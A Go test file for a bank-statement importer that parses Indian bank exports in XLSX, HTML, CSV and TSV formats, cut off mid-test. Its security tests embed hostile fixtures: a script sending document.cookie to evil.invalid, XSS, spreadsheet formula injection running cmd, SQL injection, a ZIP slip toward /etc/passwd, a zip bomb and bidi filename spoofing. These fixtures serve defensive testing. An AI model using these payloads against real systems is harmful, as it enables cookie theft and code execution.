package importer

import (
	"archive/zip"
	"bytes"
	"errors"
	"fmt"
	"strings"
	"testing"

	"github.com/xuri/excelize/v2"
)

func buildTestXlsx(t *testing.T, build func(f *excelize.File)) []byte {
	t.Helper()
	f := excelize.NewFile()
	defer f.Close()
	build(f)
	buf, err := f.WriteToBuffer()
	if err != nil {
		t.Fatalf("failed to serialize xlsx: %v", err)
	}
	return buf.Bytes()
}

func TestDetectAndParseStatement_RealMultiSheetXlsx(t *testing.T) {
	raw := buildTestXlsx(t, func(f *excelize.File) {
		// Sheet 1: cover summary (should be skipped in favor of transaction table on Sheet 2)
		_ = f.SetSheetName("Sheet1", "Account Summary")
		_ = f.SetCellValue("Account Summary", "A1", "HDFC Bank Statement Summary")
		_ = f.SetCellValue("Account Summary", "A2", "Customer Name: Ananya")

		// Sheet 2: real bank transactions with top banners, formula, refund, CC bill, opening balance
		_, _ = f.NewSheet("Transactions")
		_ = f.SetCellValue("Transactions", "A1", "HDFC BANK LTD - STATEMENT")
		_ = f.SetCellValue("Transactions", "A2", "Period: Dec 2026")
		headers := []string{"Date", "Narration", "Chq./Ref.No.", "Withdrawal Amt.", "Deposit Amt.", "Closing Balance"}
		for idx, h := range headers {
			cell, _ := excelize.CoordinatesToCellName(idx+1, 4)
			_ = f.SetCellValue("Transactions", cell, h)
		}

		rows := [][]any{
			{"01/12/2026", "Opening Balance", "", "", "", "50000.00"},
			{"02/12/2026", "UPI/ZOMATO/ORDER123", "UTR000111222", "450.50", "", "49549.50"},
			{"03/12/2026", "UPI/CRED PAY/CC BILL", "UTR000111333", "12000.00", "", "37549.50"},
			{"04/12/2026", "REFUND-AMAZON PAY", "UTR000111444", "", "899.00", "38448.50"},
			// Excel serial date 46361 corresponds to 2026-12-05
			{46361, "NETFLIX INDIA", "UTR000111555", "649", "", "37799.50"},
		}
		for rIdx, r := range rows {
			for cIdx, v := range r {
				cell, _ := excelize.CoordinatesToCellName(cIdx+1, 5+rIdx)
				_ = f.SetCellValue("Transactions", cell, v)
			}
		}
	})

	parsed, err := DetectAndParseStatement(raw, ParseOptions{Preset: "AUTO"})
	if err != nil {
		t.Fatalf("unexpected parse error: %v", err)
	}
	if parsed.FileFormat != "XLSX" {
		t.Fatalf("expected FileFormat=XLSX, got %s", parsed.FileFormat)
	}
	if parsed.DetectedBank != "HDFC" {
		t.Fatalf("expected DetectedBank=HDFC, got %s", parsed.DetectedBank)
	}
	if parsed.SheetName != "Transactions" {
		t.Fatalf("expected SheetName=Transactions, got %s", parsed.SheetName)
	}
	if len(parsed.AvailableSheets) != 1 || parsed.AvailableSheets[0] != "Transactions" {
		t.Fatalf("expected AvailableSheets=[Transactions], got %v", parsed.AvailableSheets)
	}
	if len(parsed.Rows) != 4 {
		t.Fatalf("expected 4 rows (excluding Opening Balance), got %d", len(parsed.Rows))
	}

	if parsed.Rows[0].Amount != 45050 || parsed.Rows[0].Type != "EXPENSE" || parsed.Rows[0].ReferenceID != "UTR000111222" {
		t.Fatalf("unexpected row 0: %+v", parsed.Rows[0])
	}
	if !parsed.Rows[1].IsCreditCardBill || parsed.Rows[1].Type != "TRANSFER" {
		t.Fatalf("expected row 1 flagged as credit card bill TRANSFER, got %+v", parsed.Rows[1])
	}
	if !parsed.Rows[2].IsRefund || parsed.Rows[2].Type != "INCOME" || parsed.Rows[2].Amount != 89900 {
		t.Fatalf("expected row 2 refund INCOME 89900, got %+v", parsed.Rows[2])
	}
	if !strings.HasPrefix(parsed.Rows[3].Date, "2026-12-05") || parsed.Rows[3].Amount != 64900 {
		t.Fatalf("expected Excel serial row 3 on 2026-12-05 amt 64900, got %+v", parsed.Rows[3])
	}
	if parsed.TotalDebitedPaise != 45050+1200000+64900 || parsed.TotalCreditPaise != 89900 {
		t.Fatalf("unexpected totals debit=%d credit=%d", parsed.TotalDebitedPaise, parsed.TotalCreditPaise)
	}
}

func TestDetectAndParseStatement_MultiSheetMergeAndPersonalColumns(t *testing.T) {
	raw := buildTestXlsx(t, func(f *excelize.File) {
		_ = f.SetSheetName("Sheet1", "Dec26")
		_ = f.SetCellValue("Dec26", "A1", "S.No")
		_ = f.SetCellValue("Dec26", "B1", "Date")
		_ = f.SetCellValue("Dec26", "C1", "Item")
		_ = f.SetCellValue("Dec26", "D1", "Spent")
		_ = f.SetCellValue("Dec26", "A2", "1")
		_ = f.SetCellValue("Dec26", "B2", "04/12/2026")
		_ = f.SetCellValue("Dec26", "C2", "Zepto Groceries")
		_ = f.SetCellValue("Dec26", "D2", "525.00")

		_, _ = f.NewSheet("Nov26")
		_ = f.SetCellValue("Nov26", "A1", "S.No")
		_ = f.SetCellValue("Nov26", "B1", "Date")
		_ = f.SetCellValue("Nov26", "C1", "Notes")
		_ = f.SetCellValue("Nov26", "D1", "Amount")
		_ = f.SetCellValue("Nov26", "A2", "1")
		_ = f.SetCellValue("Nov26", "B2", "20/11/2026")
		_ = f.SetCellValue("Nov26", "C2", "Metro Recharge")
		_ = f.SetCellValue("Nov26", "D2", "300.00")

		_, _ = f.NewSheet("Notes")
		_ = f.SetCellValue("Notes", "A1", "Personal Budget Goals 2026")
	})

	// 1. Default (empty / "ALL") merges all transaction sheets cleanly and picks Item/Notes over S.No
	merged, err := DetectAndParseStatement(raw, ParseOptions{Preset: "AUTO"})
	if err != nil {
		t.Fatalf("multi-sheet merge error: %v", err)
	}
	if merged.SelectedSheet != "ALL" || merged.SheetName != "2 sheets" {
		t.Fatalf("expected SelectedSheet=ALL SheetName='2 sheets', got %q %q", merged.SelectedSheet, merged.SheetName)
	}
	if len(merged.AvailableSheets) != 2 || merged.AvailableSheets[0] != "Dec26" || merged.AvailableSheets[1] != "Nov26" {
		t.Fatalf("expected AvailableSheets=[Dec26 Nov26], got %v", merged.AvailableSheets)
	}
	if len(merged.Rows) != 2 {
		t.Fatalf("expected 2 merged rows across Dec26 and Nov26, got %d", len(merged.Rows))
	}
	if merged.Rows[0].MerchantName != "Zepto Groceries" || merged.Rows[0].SheetName != "Dec26" || merged.Rows[0].Amount != 52500 {
		t.Fatalf("unexpected merged row 0: %+v", merged.Rows[0])
	}
	if merged.Rows[1].MerchantName != "Metro Recharge" || merged.Rows[1].SheetName != "Nov26" || merged.Rows[1].Amount != 30000 {
		t.Fatalf("unexpected merged row 1: %+v", merged.Rows[1])
	}

	// 2. Filtering to single sheet "Nov26" keeps AvailableSheets intact so UI pills stay visible
	novOnly, err := DetectAndParseStatement(raw, ParseOptions{Preset: "AUTO", SheetName: "Nov26"})
	if err != nil {
		t.Fatalf("single-sheet filter error: %v", err)
	}
	if novOnly.SelectedSheet != "Nov26" || len(novOnly.Rows) != 1 || novOnly.Rows[0].MerchantName != "Metro Recharge" {
		t.Fatalf("unexpected filtered sheet parse: %+v", novOnly)
	}
	if len(novOnly.AvailableSheets) != 2 {
		t.Fatalf("expected AvailableSheets preserved when filtering, got %v", novOnly.AvailableSheets)
	}
}

func TestDetectAndParseStatement_HTMLXlsAndScriptStripping(t *testing.T) {
	htmlXls := `<!DOCTYPE html>
<html>
<head>
  <title>SBI Account Statement</title>
  <script>fetch('https://evil.invalid/steal?cookie=' + document.cookie)</script>
  <style>body { font-family: Arial; }</style>
</head>
<body>
  <script>alert('xss')</script>
  <table><tr><td>Branch: MG Road</td></tr></table>
  <table>
    <thead>
      <tr>
        <th>Txn Date</th>
        <th>Description</th>
        <th>Ref No./Cheque No.</th>
        <th>Debit</th>
        <th>Credit</th>
        <th>Balance</th>
      </tr>
    </thead>
    <tbody>
      <tr>
        <td>10-Dec-2026</td>
        <td>SWIGGY INSTAMART&amp;FOOD</td>
        <td>SBIREF991</td>
        <td>325.75</td>
        <td></td>
        <td>12000.00</td>
      </tr>
      <tr>
        <td>11/12/2026</td>
        <td>SALARY ACME CORP</td>
        <td>SBIREF992</td>
        <td></td>
        <td>1,25,000.00</td>
        <td>137000.00</td>
      </tr>
    </tbody>
  </table>
</body>
</html>`

	parsed, err := DetectAndParseStatement([]byte(htmlXls), ParseOptions{Preset: "AUTO"})
	if err != nil {
		t.Fatalf("HTML XLS parse error: %v", err)
	}
	if parsed.FileFormat != "HTML_XLS" {
		t.Fatalf("expected FileFormat=HTML_XLS, got %s", parsed.FileFormat)
	}
	if len(parsed.Rows) != 2 {
		t.Fatalf("expected 2 rows, got %d", len(parsed.Rows))
	}
	if parsed.Rows[0].MerchantName != "SWIGGY INSTAMART&FOOD" || parsed.Rows[0].Amount != 32575 {
		t.Fatalf("unexpected html row 0: %+v", parsed.Rows[0])
	}
	if parsed.Rows[1].Amount != 12500000 || parsed.Rows[1].Type != "INCOME" {
		t.Fatalf("unexpected html row 1: %+v", parsed.Rows[1])
	}
}

func TestDetectAndParseStatement_TSVWithBOMAndSignedAmountDrCr(t *testing.T) {
	tsv := "\uFEFFTran Date\tParticulars\tAmount\tDr / Cr\tUTR\n" +
		"2026-12-01\tUBER TRIP\t240.00\tDR\tAX101\n" +
		"2026-12-02\tCASHBACK BONUS\t50.00\tCR\tAX102\n"

	parsed, err := DetectAndParseStatement([]byte(tsv), ParseOptions{Preset: "AUTO"})
	if err != nil {
		t.Fatalf("TSV parse error: %v", err)
	}
	if parsed.FileFormat != "TSV" {
		t.Fatalf("expected TSV, got %s", parsed.FileFormat)
	}
	if len(parsed.Rows) != 2 {
		t.Fatalf("expected 2 rows, got %d", len(parsed.Rows))
	}
	if parsed.Rows[0].Type != "EXPENSE" || parsed.Rows[1].Type != "INCOME" || !parsed.Rows[1].IsRefund {
		t.Fatalf("unexpected parsed types: %+v", parsed.Rows)
	}
}

func TestDetectAndParseStatement_AdversarialSecurityPayloads(t *testing.T) {
	cases := []struct {
		name    string
		payload []byte
		wantErr error
	}{
		{
			name:    "Empty file",
			payload: []byte("   \n\t "),
			wantErr: ErrEmptyStatement,
		},
		{
			name:    "PDF disguised as xlsx",
			payload: []byte("%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>"),
			wantErr: ErrPdfNotSupported,
		},
		{
			name:    "PDF with leading whitespace",
			payload: []byte("\r\n  %PDF-1.4\n..."),
			wantErr: ErrPdfNotSupported,
		},
		{
			name:    "OLE2 legacy binary xls",
			payload: []byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1, 0x00, 0x00},
			wantErr: ErrLegacyBinaryXls,
		},
		{
			name:    "ELF Linux binary",
			payload: []byte{0x7F, 'E', 'L', 'F', 0x02, 0x01, 0x01, 0x00},
			wantErr: ErrUnsupportedBinary,
		},
		{
			name:    "Windows PE MZ executable",
			payload: []byte{'M', 'Z', 0x90, 0x00, 0x03, 0x00, 0x00, 0x00},
			wantErr: ErrUnsupportedBinary,
		},
		{
			name:    "Mach-O macOS binary",
			payload: []byte{0xCF, 0xFA, 0xED, 0xFE, 0x07, 0x00, 0x00, 0x01},
			wantErr: ErrUnsupportedBinary,
		},
		{
			name:    "PNG image disguised as csv",
			payload: []byte{0x89, 'P', 'N', 'G', 0x0D, 0x0A, 0x1A, 0x0A, 'D', 'a', 't', 'e'},
			wantErr: ErrUnsupportedBinary,
		},
		{
			name:    "CSV with NUL byte injection",
			payload: []byte("Date,Narration,Amount\n2026-12-01,Test\x00evil,100.00"),
			wantErr: ErrUnsupportedBinary,
		},
		{
			name:    "File exceeding 5 MB cap",
			payload: bytes.Repeat([]byte("A"), MaxUploadBytes+1),
			wantErr: ErrFileTooLarge,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := DetectAndParseStatement(tc.payload, ParseOptions{Preset: "AUTO"})
			if !errors.Is(err, tc.wantErr) {
				t.Fatalf("expected error %v, got %v", tc.wantErr, err)
			}
		})
	}
}

func TestDetectAndParseStatement_ZipBombAndZipSlip(t *testing.T) {
	t.Run("ZIP Slip path traversal entry", func(t *testing.T) {
		var buf bytes.Buffer
		zw := zip.NewWriter(&buf)
		w, _ := zw.Create("../../../../etc/passwd")
		_, _ = w.Write([]byte("root:x:0:0:root:/root:/bin/bash"))
		_ = zw.Close()

		_, err := DetectAndParseStatement(buf.Bytes(), ParseOptions{Preset: "AUTO"})
		if !errors.Is(err, ErrZipBombDetected) {
			t.Fatalf("expected ErrZipBombDetected for ZIP slip, got %v", err)
		}
	})

	t.Run("ZIP Bomb exceeding 25MB uncompressed cap", func(t *testing.T) {
		var buf bytes.Buffer
		zw := zip.NewWriter(&buf)
		w, _ := zw.Create("xl/worksheets/sheet1.xml")
		chunk := bytes.Repeat([]byte(" "), 1024*1024) // 1 MB highly compressible zeroes/spaces
		for i := 0; i < 27; i++ {
			_, _ = w.Write(chunk)
		}
		_ = zw.Close()

		if buf.Len() > MaxUploadBytes {
			t.Fatalf("test assumption violated: compressed bomb %d bytes exceeded upload limit", buf.Len())
		}

		_, err := DetectAndParseStatement(buf.Bytes(), ParseOptions{Preset: "AUTO"})
		if !errors.Is(err, ErrZipBombDetected) {
			t.Fatalf("expected ErrZipBombDetected, got %v", err)
		}
	})

	t.Run("Non-XLSX regular ZIP archive rejected safely", func(t *testing.T) {
		var buf bytes.Buffer
		zw := zip.NewWriter(&buf)
		w, _ := zw.Create("readme.txt")
		_, _ = w.Write([]byte("just a plain zip"))
		_ = zw.Close()

		_, err := DetectAndParseStatement(buf.Bytes(), ParseOptions{Preset: "AUTO"})
		if !errors.Is(err, ErrUnsupportedBinary) {
			t.Fatalf("expected ErrUnsupportedBinary, got %v", err)
		}
	})
}

func TestDetectAndParseStatement_FormulaInjectionBidiAndRowLimits(t *testing.T) {
	t.Run("Formula injection and RTL Bidi sanitization", func(t *testing.T) {
		csvPayload := strings.Join([]string{
			"Date,Narration,Debit,Ref",
			"2026-12-01,=cmd|'/C calc'!A0,500.00,=HYPERLINK(\"http://evil\")",
			"2026-12-02,@SUM(1+1)*cmd,250.00,REF2",
			"2026-12-03,+1+1,100.00,REF3",
			"2026-12-04,\u202Egp.bat\u200B Coffee,120.00,REF4",
		}, "\n")

		parsed, err := DetectAndParseStatement([]byte(csvPayload), ParseOptions{Preset: "AUTO"})
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		if len(parsed.Rows) != 4 {
			t.Fatalf("expected 4 rows, got %d", len(parsed.Rows))
		}
		for i, r := range parsed.Rows[:3] {
			if !strings.HasPrefix(r.MerchantName, "'") {
				t.Fatalf("row %d formula injection not neutralized: %q", i, r.MerchantName)
			}
		}
		if !strings.HasPrefix(parsed.Rows[0].ReferenceID, "'=") {
			t.Fatalf("reference formula injection not neutralized: %q", parsed.Rows[0].ReferenceID)
		}
		if strings.ContainsRune(parsed.Rows[3].MerchantName, '\u202E') || strings.ContainsRune(parsed.Rows[3].MerchantName, '\u200B') {
			t.Fatalf("bidi or zero-width runes leaked: %q", parsed.Rows[3].MerchantName)
		}
	})

	t.Run("Invalid calendar dates and huge overflow amounts skipped safely", func(t *testing.T) {
		csvPayload := strings.Join([]string{
			"Date,Narration,Debit,Credit",
			"31/02/2026,INVALID FEB 31,100.00,",
			"15/05/1850,ANCIENT YEAR,100.00,",
			"10/12/2026,OVERFLOW BILLION,9999999999.00,",
			"10/12/2026,NaN MERCH,NaN,",
			"10/12/2026,VALID COFFEE,150.00,",
		}, "\n")

		parsed, err := DetectAndParseStatement([]byte(csvPayload), ParseOptions{Preset: "AUTO"})
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		if len(parsed.Rows) != 1 || parsed.Rows[0].MerchantName != "VALID COFFEE" {
			t.Fatalf("expected only 1 valid row, got %+v", parsed.Rows)
		}
		if parsed.SkippedInvalid < 4 {
			t.Fatalf("expected >=4 SkippedInvalid rows, got %d", parsed.SkippedInvalid)
		}
	})

	t.Run("More than 2000 rows returns ErrTooManyRows", func(t *testing.T) {
		var sb strings.Builder
		sb.WriteString("Date,Narration,Debit\n")
		for i := 0; i <= MaxParsedRows; i++ {
			sb.WriteString(fmt.Sprintf("2026-12-01,MERCHANT %d,10.00\n", i))
		}
		_, err := DetectAndParseStatement([]byte(sb.String()), ParseOptions{Preset: "AUTO"})
		if !errors.Is(err, ErrTooManyRows) {
			t.Fatalf("expected ErrTooManyRows, got %v", err)
		}
	})
}

func TestDetectAndParseStatement_CustomColumnMapping(t *testing.T) {
	csvPayload := "ColA,Posted,Payee,Outflow,Inflow,NoteID\n" +
		"ignored,2026-12-05,BLUE TOKAI,420.00,,UTR77\n"

	amtIdx := -1
	refIdx := 5
	_ = amtIdx
	parsed, err := DetectAndParseStatement([]byte(csvPayload), ParseOptions{
		Preset: "CUSTOM",
		CustomMapping: &ColumnMapping{
			DateIndex:      1,
			NarrationIndex: 2,
			DebitIndex:     3,
			CreditIndex:    4,
			RefIndex:       &refIdx,
		},
	})
	if err != nil {
		t.Fatalf("custom mapping error: %v", err)
	}
	if parsed.DetectedBank != "CUSTOM" || len(parsed.Rows) != 1 {
		t.Fatalf("unexpected custom result: %+v", parsed)
	}
	if parsed.Rows[0].MerchantName != "BLUE TOKAI" || parsed.Rows[0].Amount != 42000 || parsed.Rows[0].ReferenceID != "UTR77" {
		t.Fatalf("unexpected custom row: %+v", parsed.Rows[0])
	}
}

func TestDetectAndParseStatement_FinancialDataCorrectness(t *testing.T) {
	t.Run("Single unsigned Amount column auto-classifies Salary/Refund/Cashback as INCOME and Expenses as EXPENSE", func(t *testing.T) {
		raw := buildTestXlsx(t, func(f *excelize.File) {
			_ = f.SetSheetName("Sheet1", "Dec26")
			_ = f.SetCellValue("Dec26", "A1", "S.NO")
			_ = f.SetCellValue("Dec26", "B1", "Date")
			_ = f.SetCellValue("Dec26", "C1", "Transactions")
			_ = f.SetCellValue("Dec26", "E1", "Amount")

			_ = f.SetCellValue("Dec26", "A2", "1")
			_ = f.SetCellValue("Dec26", "B2", "12/07/2026")
			_ = f.SetCellValue("Dec26", "C2", "Salary")
			_ = f.SetCellValue("Dec26", "E2", "50367")

			_ = f.SetCellValue("Dec26", "A3", "4")
			_ = f.SetCellValue("Dec26", "B3", "12/04/2026")
			_ = f.SetCellValue("Dec26", "C3", "Food")
			_ = f.SetCellValue("Dec26", "E3", "525")

			_ = f.SetCellValue("Dec26", "A4", "5")
			_ = f.SetCellValue("Dec26", "B4", "12/04/2026")
			_ = f.SetCellValue("Dec26", "C4", "Travel")
			_ = f.SetCellValue("Dec26", "E4", "560")

			_ = f.SetCellValue("Dec26", "A5", "6")
			_ = f.SetCellValue("Dec26", "B5", "12/05/2026")
			_ = f.SetCellValue("Dec26", "C5", "Recharges and Subscriptions")
			_ = f.SetCellValue("Dec26", "E5", "149")

			_ = f.SetCellValue("Dec26", "A6", "10")
			_ = f.SetCellValue("Dec26", "B6", "12/05/2026")
			_ = f.SetCellValue("Dec26", "C6", "Grocery")
			_ = f.SetCellValue("Dec26", "E6", "1250")
		})

		amtIdx := 4
		refIdx := 0
		parsed, err := DetectAndParseStatement(raw, ParseOptions{
			Preset: "CUSTOM",
			CustomMapping: &ColumnMapping{
				DateIndex:      1,
				NarrationIndex: 2,
				DebitIndex:     -1,
				CreditIndex:    -1,
				AmountIndex:    &amtIdx,
				RefIndex:       &refIdx,
			},
		})
		if err != nil {
			t.Fatalf("parse error: %v", err)
		}
		if len(parsed.Rows) != 5 {
			t.Fatalf("expected 5 rows, got %d", len(parsed.Rows))
		}
		// Salary must land in INCOME (In ₹50,367), remaining 4 in EXPENSE (Out ₹2,484)
		if parsed.Rows[0].Type != "INCOME" || parsed.Rows[0].Amount != 5036700 {
			t.Fatalf("Salary must be INCOME 5036700, got %+v", parsed.Rows[0])
		}
		if parsed.TotalCreditPaise != 5036700 {
			t.Fatalf("expected TotalCreditPaise=5036700, got %d", parsed.TotalCreditPaise)
		}
		wantDebit := int64((525 + 560 + 149 + 1250) * 100)
		if parsed.TotalDebitedPaise != wantDebit {
			t.Fatalf("expected TotalDebitedPaise=%d, got %d", wantDebit, parsed.TotalDebitedPaise)
		}
		// Month "Dec26" disambiguates 12/07/2026 -> 2026-12-07 instead of July 12!
		if !strings.HasPrefix(parsed.Rows[0].Date, "2026-12-07") || !strings.HasPrefix(parsed.Rows[1].Date, "2026-12-04") {
			t.Fatalf("expected December 2026 dates from Dec26 sheet, got row0=%s row1=%s", parsed.Rows[0].Date, parsed.Rows[1].Date)
		}
		// Empty header D (col 3) must remain selectable with placeholder name
		if len(parsed.Headers) < 5 || parsed.Headers[3] != "Column D" {
			t.Fatalf("expected Column D placeholder for empty header, got %v", parsed.Headers)
		}
	})

	t.Run("Single Amount column with explicit negative numbers treats unsigned positives as INCOME and negatives/parentheses as EXPENSE", func(t *testing.T) {
		csvData := "Date,Description,Amount\n" +
			"2026-12-01,Monthly Salary,50000.00\n" +
			"2026-12-02,Swiggy,-450.50\n" +
			"2026-12-03,Uber,(220.00)\n"
		parsed, err := DetectAndParseStatement([]byte(csvData), ParseOptions{Preset: "AUTO"})
		if err != nil {
			t.Fatalf("parse error: %v", err)
		}
		if len(parsed.Rows) != 3 {
			t.Fatalf("expected 3 rows, got %d", len(parsed.Rows))
		}
		if parsed.Rows[0].Type != "INCOME" || parsed.Rows[0].Amount != 5000000 {
			t.Fatalf("positive salary row must be INCOME 5000000, got %+v", parsed.Rows[0])
		}
		if parsed.Rows[1].Type != "EXPENSE" || parsed.Rows[1].Amount != 45050 {
			t.Fatalf("negative Swiggy row must be EXPENSE 45050, got %+v", parsed.Rows[1])
		}
		if parsed.Rows[2].Type != "EXPENSE" || parsed.Rows[2].Amount != 22000 {
			t.Fatalf("parenthesized Uber row must be EXPENSE 22000, got %+v", parsed.Rows[2])
		}
	})

	t.Run("Unlabelled Dr/Cr column with Income/Expense/In/Out/+/- values overrides defaults accurately", func(t *testing.T) {
		raw := buildTestXlsx(t, func(f *excelize.File) {
			_ = f.SetCellValue("Sheet1", "A1", "Date")
			_ = f.SetCellValue("Sheet1", "B1", "Item")
			_ = f.SetCellValue("Sheet1", "C1", "") // Missing header holds Flow type!
			_ = f.SetCellValue("Sheet1", "D1", "Amount")

			_ = f.SetCellValue("Sheet1", "A2", "01/12/2026")
			_ = f.SetCellValue("Sheet1", "B2", "Freelance Project")
			_ = f.SetCellValue("Sheet1", "C2", "Income")
			_ = f.SetCellValue("Sheet1", "D2", "25000")

			_ = f.SetCellValue("Sheet1", "A3", "02/12/2026")
			_ = f.SetCellValue("Sheet1", "B3", "Bonus")
			_ = f.SetCellValue("Sheet1", "C3", "Out") // Explicit debit/out overrides keyword
			_ = f.SetCellValue("Sheet1", "D3", "1000")

			_ = f.SetCellValue("Sheet1", "A4", "03/12/2026")
			_ = f.SetCellValue("Sheet1", "B4", "Friend Settled")
			_ = f.SetCellValue("Sheet1", "C4", "In")
			_ = f.SetCellValue("Sheet1", "D4", "500")
		})

		parsed, err := DetectAndParseStatement(raw, ParseOptions{Preset: "AUTO"})
		if err != nil {
			t.Fatalf("parse error: %v", err)
		}
		if len(parsed.Rows) != 3 {
			t.Fatalf("expected 3 rows, got %d", len(parsed.Rows))
		}
		if parsed.Rows[0].Type != "INCOME" || parsed.Rows[1].Type != "EXPENSE" || parsed.Rows[2].Type != "INCOME" {
			t.Fatalf("unexpected Dr/Cr classification: %+v", parsed.Rows)
		}
		if parsed.TotalCreditPaise != 2550000 || parsed.TotalDebitedPaise != 100000 {
			t.Fatalf("expected credit=2550000 debit=100000, got credit=%d debit=%d", parsed.TotalCreditPaise, parsed.TotalDebitedPaise)
		}
	})

	t.Run("Native Excel numeric dates with US m/d/yy format preserve exact calendar date", func(t *testing.T) {
		raw := buildTestXlsx(t, func(f *excelize.File) {
			styleID, err := f.NewStyle(&excelize.Style{NumFmt: 14}) // mm-dd-yy Excel US format
			if err != nil {
				t.Fatalf("new style: %v", err)
			}
			_ = f.SetCellValue("Sheet1", "A1", "Date")
			_ = f.SetCellValue("Sheet1", "B1", "Description")
			_ = f.SetCellValue("Sheet1", "C1", "Debit")
			_ = f.SetCellValue("Sheet1", "D1", "Credit")

			// 46360 = Dec 4, 2026; formatted as 12-04-26 by numFmt 14
			_ = f.SetCellValue("Sheet1", "A2", 46360)
			_ = f.SetCellStyle("Sheet1", "A2", "A2", styleID)
			_ = f.SetCellValue("Sheet1", "B2", "Zomato")
			_ = f.SetCellValue("Sheet1", "C2", "350")

			// Numeric Salary amount 50367 (also between 32874..55000!) must NOT be converted to a date
			_ = f.SetCellValue("Sheet1", "A3", 46361) // Dec 5, 2026
			_ = f.SetCellStyle("Sheet1", "A3", "A3", styleID)
			_ = f.SetCellValue("Sheet1", "B3", "Salary")
			_ = f.SetCellValue("Sheet1", "D3", "50367")
		})

		parsed, err := DetectAndParseStatement(raw, ParseOptions{Preset: "AUTO"})
		if err != nil {
			t.Fatalf("parse error: %v", err)
		}
		if !strings.HasPrefix(parsed.Rows[0].Date, "2026-12-04") || !strings.HasPrefix(parsed.Rows[1].Date, "2026-12-05") {
			t.Fatalf("Excel serial date misparsed under US format: row0=%s row1=%s", parsed.Rows[0].Date, parsed.Rows[1].Date)
		}
		if parsed.Rows[1].Amount != 5036700 || parsed.Rows[1].Type != "INCOME" {
			t.Fatalf("Salary numeric amount corrupted or wrong type: %+v", parsed.Rows[1])
		}
	})
}

func TestDetectAndParseStatement_MajorBankFormatsAndNegativeCases(t *testing.T) {
	t.Run("ICICI Bank multi-row banner xlsx with refund and duplicate skip", func(t *testing.T) {
		raw := buildTestXlsx(t, func(f *excelize.File) {
			_ = f.SetCellValue("Sheet1", "A1", "Detailed Statement - ICICI Bank Ltd")
			_ = f.SetCellValue("Sheet1", "A2", "Account No: XXXXXXXX4102")
			_ = f.SetCellValue("Sheet1", "A4", "Value Date")
			_ = f.SetCellValue("Sheet1", "B4", "Transaction Date")
			_ = f.SetCellValue("Sheet1", "C4", "Cheque Number")
			_ = f.SetCellValue("Sheet1", "D4", "Transaction Remarks")
			_ = f.SetCellValue("Sheet1", "E4", "Withdrawal Amount (INR)")
			_ = f.SetCellValue("Sheet1", "F4", "Deposit Amount (INR)")
			_ = f.SetCellValue("Sheet1", "G4", "Balance (INR)")

			data := [][]any{
				{"01/12/2026", "01/12/2026", "ICIC1001", "UPI/BLINKIT/GROCERIES", "742.50", "", "25000.00"},
				{"01/12/2026", "01/12/2026", "ICIC1001", "UPI/BLINKIT/GROCERIES DUP", "742.50", "", "25000.00"},
				{"02/12/2026", "02/12/2026", "ICIC1002", "REV-UPI/BLINKIT/REFUND", "", "150.00", "25150.00"},
				{"31/02/2026", "31/02/2026", "ICIC9999", "CORRUPT FEB 31 DATE", "999.00", "", "24151.00"},
				{"", "", "", "Total", "742.50", "150.00", ""},
			}
			for rIdx, r := range data {
				for cIdx, v := range r {
					cell, _ := excelize.CoordinatesToCellName(cIdx+1, 5+rIdx)
					_ = f.SetCellValue("Sheet1", cell, v)
				}
			}
		})

		parsed, err := DetectAndParseStatement(raw, ParseOptions{Preset: "AUTO"})
		if err != nil {
			t.Fatalf("ICICI parse err: %v", err)
		}
		if parsed.DetectedBank != "ICICI" {
			t.Fatalf("expected ICICI bank, got %s", parsed.DetectedBank)
		}
		if parsed.ValidCount != 2 || parsed.DuplicateCount != 1 {
			t.Fatalf("expected valid=2 dup=1, got valid=%d dup=%d rows=%+v", parsed.ValidCount, parsed.DuplicateCount, parsed.Rows)
		}
		if parsed.TotalDebitedPaise != 74250 || parsed.TotalCreditPaise != 15000 {
			t.Fatalf("expected debit=74250 credit=15000, got debit=%d credit=%d", parsed.TotalDebitedPaise, parsed.TotalCreditPaise)
		}
	})

	t.Run("Axis Bank CSV with DR/CR column, SQLi & Formula Injection payloads", func(t *testing.T) {
		csvData := strings.Join([]string{
			"Tran Date,Chq No,Particulars,DR|CR,Amount(INR),Bal(INR)",
			"03-12-2026,AXUTR01,\"UPI/ZOMATO'; DROP TABLE transactions;--\",DR,\"1,250.50\",\"40,000.00\"",
			"04-12-2026,AXUTR02,=cmd|'/C calc'!A0,DR,500.00,\"39,500.00\"",
			"05-12-2026,AXUTR03,NEFT/ACME CORP/SALARY,CR,\"85,000.00\",\"1,24,500.00\"",
			"06-12-2026,AXUTR04,INVALID ZERO AMOUNT,DR,0.00,\"1,24,500.00\"",
		}, "\n")

		parsed, err := DetectAndParseStatement([]byte(csvData), ParseOptions{Preset: "AUTO"})
		if err != nil {
			t.Fatalf("Axis parse err: %v", err)
		}
		if parsed.ValidCount != 3 || parsed.TotalDebitedPaise != 175050 || parsed.TotalCreditPaise != 8500000 {
			t.Fatalf("unexpected Axis totals: valid=%d debit=%d credit=%d", parsed.ValidCount, parsed.TotalDebitedPaise, parsed.TotalCreditPaise)
		}
		if !strings.HasPrefix(parsed.Rows[1].MerchantName, "'=") {
			t.Fatalf("formula injection not sanitized: %q", parsed.Rows[1].MerchantName)
		}
		if parsed.Rows[2].Type != "INCOME" {
			t.Fatalf("expected Axis CR salary INCOME, got %+v", parsed.Rows[2])
		}
	})

	t.Run("Kotak Mahindra xlsx with Value Date, Transaction Details, Dr / Cr and Amount", func(t *testing.T) {
		raw := buildTestXlsx(t, func(f *excelize.File) {
			_ = f.SetCellValue("Sheet1", "A1", "Value Date")
			_ = f.SetCellValue("Sheet1", "B1", "Transaction Details")
			_ = f.SetCellValue("Sheet1", "C1", "Chq / Ref No")
			_ = f.SetCellValue("Sheet1", "D1", "Amount")
			_ = f.SetCellValue("Sheet1", "E1", "Dr / Cr")

			_ = f.SetCellValue("Sheet1", "A2", "02-12-2026")
			_ = f.SetCellValue("Sheet1", "B2", "ATM CASH WITHDRAWAL")
			_ = f.SetCellValue("Sheet1", "C2", "KTK111")
			_ = f.SetCellValue("Sheet1", "D2", "2000.00")
			_ = f.SetCellValue("Sheet1", "E2", "DR")

			_ = f.SetCellValue("Sheet1", "A3", "03-12-2026")
			_ = f.SetCellValue("Sheet1", "B3", "INTEREST CREDIT")
